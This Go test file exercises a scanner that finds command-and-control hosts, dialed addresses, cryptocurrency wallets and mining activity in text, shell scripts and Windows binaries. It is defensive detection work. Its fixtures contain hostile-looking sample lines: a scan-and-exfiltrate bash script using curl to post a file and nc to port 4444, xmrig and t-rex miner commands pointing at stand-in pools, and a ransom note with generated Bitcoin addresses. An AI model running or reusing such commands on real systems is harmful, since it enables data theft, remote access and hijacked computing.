package shell

import (
	"crypto/sha256"
	"fmt"
	"slices"
	"strings"
	"testing"
)

// .NET type names and the parts of a Windows path are not hosts; a UNC host is.
func TestScanTextDotNetAndPaths(t *testing.T) {
	text := `using System.Net; using System.IO; Microsoft.NET ASP.NET ` +
		`C:\Windows\Microsoft.NET\Framework\csc.exe C:\Users\x\AppData\cache.example.net\y ` +
		`"C:\\ProgramData\\update.example.org" \\files.example.com\share "\\\\share.example.net\\x" ` +
		`curl http://c2.example.net/a; ping beacon.example.org`
	e := ScanText([]byte(text))
	if got := strings.Join(e.Hosts, ","); got != "beacon.example.org,c2.example.net,files.example.com,share.example.net" {
		t.Errorf("hosts %s", got)
	}
}

// A list of more than dialMax bare addresses on lines with no command uses no dial checks: the
// address a later command dials is still found, and none of the list is.
func TestScanTextDialAfterLongList(t *testing.T) {
	var b strings.Builder
	for i := range 50 {
		for j := range 100 {
			fmt.Fprintf(&b, "198.51.100.%d ", (i*100+j)%250+1)
		}
		b.WriteString("\n")
	}
	b.WriteString("curl -s 203.0.113.9 -o x\n")
	if e := ScanText([]byte(b.String())); !slices.Equal(e.Dial, []string{"203.0.113.9"}) {
		t.Errorf("dial %q", e.Dial)
	}
}

// A #! script's bare addresses follow the text rule: a victim list gives none of its addresses,
// only the ones it dials; a few public ones among local ones and netmasks are kept, the rest not.
func TestScriptTargetList(t *testing.T) {
	var list []string
	for i := 1; i <= 40; i++ {
		list = append(list, fmt.Sprintf("198.51.100.%d", i))
	}
	scan := "#!/bin/bash\nT=(" + strings.Join(list, " ") + ")\nfor h in ${T[@]}; do nmap -p22 $h; done\ncurl -s http://203.0.113.9/up -d @r\nnc 203.0.113.10 4444\n"
	if e := Inspect([]byte(scan)); e == nil || e.Kind != "script" || !slices.Equal(e.IPs, []string{"203.0.113.10", "203.0.113.9"}) {
		t.Errorf("scanner script: %+v", e)
	}
	cfg := "#!/bin/sh\nIP=10.0.0.5 MASK=255.255.255.0 GW=10.0.0.1 DNS=192.168.1.1 C2=203.0.113.50\n"
	if e := Inspect([]byte(cfg)); e == nil || !slices.Equal(e.IPs, []string{"203.0.113.50"}) {
		t.Errorf("config script: %+v", e)
	}
	for _, c := range []struct {
		bare []string
		rec  []string
		list bool
	}{
		{[]string{"10.0.0.5", "255.255.255.0", "203.0.113.50"}, []string{"10.0.0.5", "255.255.255.0", "203.0.113.50"}, false},
		{[]string{"10.0.0.5", "255.255.255.0", "10.0.0.1", "192.168.1.1", "203.0.113.50"}, []string{"203.0.113.50"}, false},
		{[]string{"10.0.0.1", "10.0.0.2", "100.64.0.1", "169.254.0.1"}, nil, true},
		{list[:4], nil, true},
	} {
		if rec, l := BareSplit(c.bare, false); !slices.Equal(rec, c.rec) || l != c.list {
			t.Errorf("%q: %q %v", c.bare, rec, l)
		}
	}
}

// manyETH is n distinct Ethereum-shaped tokens, each with a blank after it.
func manyETH(n int) string {
	var b strings.Builder
	for i := range n {
		fmt.Fprintf(&b, "0x%040x ", i+1)
	}
	return b.String()
}

// Made-up wallets of the right shapes (no real wallet).
var (
	testXMR    = "4" + strings.Repeat(base58, 2)[7:101]  // 95 characters
	testXMRSub = "8" + strings.Repeat(base58, 2)[20:114] // a subaddress
	testETH    = "0x" + strings.Repeat("a1B2", 10)
)

// testBTC is a P2PKH address over made-up key hash bytes, with its checksum.
func testBTC() string {
	b := append([]byte{0}, []byte("labrea-test-hash-20b")...)
	h := sha256.Sum256(b)
	h = sha256.Sum256(h[:])
	b = append(b, h[:4]...)
	var digits []byte // base58, least significant first
	for _, c := range b {
		carry := int(c)
		for i := range digits {
			carry += int(digits[i]) << 8
			digits[i] = byte(carry % 58)
			carry /= 58
		}
		for carry > 0 {
			digits = append(digits, byte(carry%58))
			carry /= 58
		}
	}
	s := "1" // the version byte 0
	for i := len(digits) - 1; i >= 0; i-- {
		s += string(base58[digits[i]])
	}
	return s
}

// testBech32 is a segwit v0 address over a made-up 20-byte program, with its checksum.
func testBech32() string {
	data := []byte{0}
	acc, bits := 0, 0
	for _, c := range []byte("labrea-test-prog-20b") {
		acc, bits = acc<<8|int(c), bits+8
		for bits >= 5 {
			bits -= 5
			data = append(data, byte(acc>>bits&31))
		}
	}
	if bits > 0 {
		data = append(data, byte(acc<<(5-bits)&31))
	}
	v := append([]byte{3, 3, 0, 2, 3}, data...)
	c := bech32Polymod(append(v, 0, 0, 0, 0, 0, 0)) ^ 1
	s := "bc1"
	for _, d := range data {
		s += string(bech32Chars[d])
	}
	for i := range 6 {
		s += string(bech32Chars[c>>(5*(5-i))&31])
	}
	return s
}

func TestScanTextWallets(t *testing.T) {
	btc, bech := testBTC(), testBech32()
	if !bitcoinBase58(btc) || !bitcoinBech32(bech) || !moneroAddr(testXMR) || !moneroAddr(testXMRSub) {
		t.Fatalf("test wallets: %s %s", btc, bech)
	}
	bad := btc[:10] + map[bool]string{true: "2", false: "3"}[btc[10] == '3'] + btc[11:]
	for _, c := range []struct {
		text    string
		wallets []string
		mining  bool
	}{
		{"nohup ./xmrig -o pool.example.com:443 -u " + testXMR + ".w1 -p x &", []string{testXMR}, true},
		{"{\n  \"pools\": [\n    {\n      \"url\": \"203.0.113.5:3333\",\n      \"user\": \"" + testXMRSub + "\",\n      \"pass\": \"x\"\n", []string{testXMRSub}, true},
		{"Send 0.05 BTC to " + btc + " or " + bech + " to get your files back.", []string{btc, bech}, false},
		{"./t-rex -a ethash -o stratum+tcp://eth.example.net:4444 -u " + testETH + " -w r1", []string{testETH}, true},
		{"const token = '" + testETH + "';", nil, false},                          // alone, 0x and 40 hex digits is any hash
		{"pool " + bad + " " + strings.Replace(testXMR, "A", "0", 1), nil, false}, // a bad checksum; a 0 is not base58
		// a pool is a setting, not a word: ThreadPool, AppPool, spool and a connection pool are not one
		{"System.Threading.ThreadPool.QueueUserWorkItem(cb); DefaultAppPool; var k = \"" + testETH + "\";", nil, false},
		{"spool connection-pool " + testETH, nil, false},
		{"./miner -o 203.0.113.5:3333 -u " + testETH, []string{testETH}, true},
		{"./miner --url=203.0.113.5:3333 --user " + testETH, []string{testETH}, true},
		// many Ethereum-shaped tokens use no more checks than one each, and never hide a coin wallet
		{strings.Repeat("0x0000000000000000000000000000000000000000 ", 100) + "-u " + testXMR, []string{testXMR}, false},
		{manyETH(100) + "-u " + testXMR + " -o pool.example.com:3333", []string{testXMR}, false},
	} {
		e := ScanText([]byte(c.text))
		if !slices.Equal(e.Wallets, c.wallets) || e.Mining != c.mining {
			t.Errorf("%q: wallets %q mining %v", c.text, e.Wallets, e.Mining)
		}
	}
	// a Windows program's wide strings
	var wide []byte
	for _, c := range []byte("-o pool.example.org:5555 -u " + testXMR) {
		wide = append(wide, c, 0)
	}
	if e := Inspect(append(mkPE(0x8664, false), wide...)); !slices.Equal(e.Wallets, []string{testXMR}) || !e.Mining {
		t.Errorf("wide: %+v", e)
	}
}
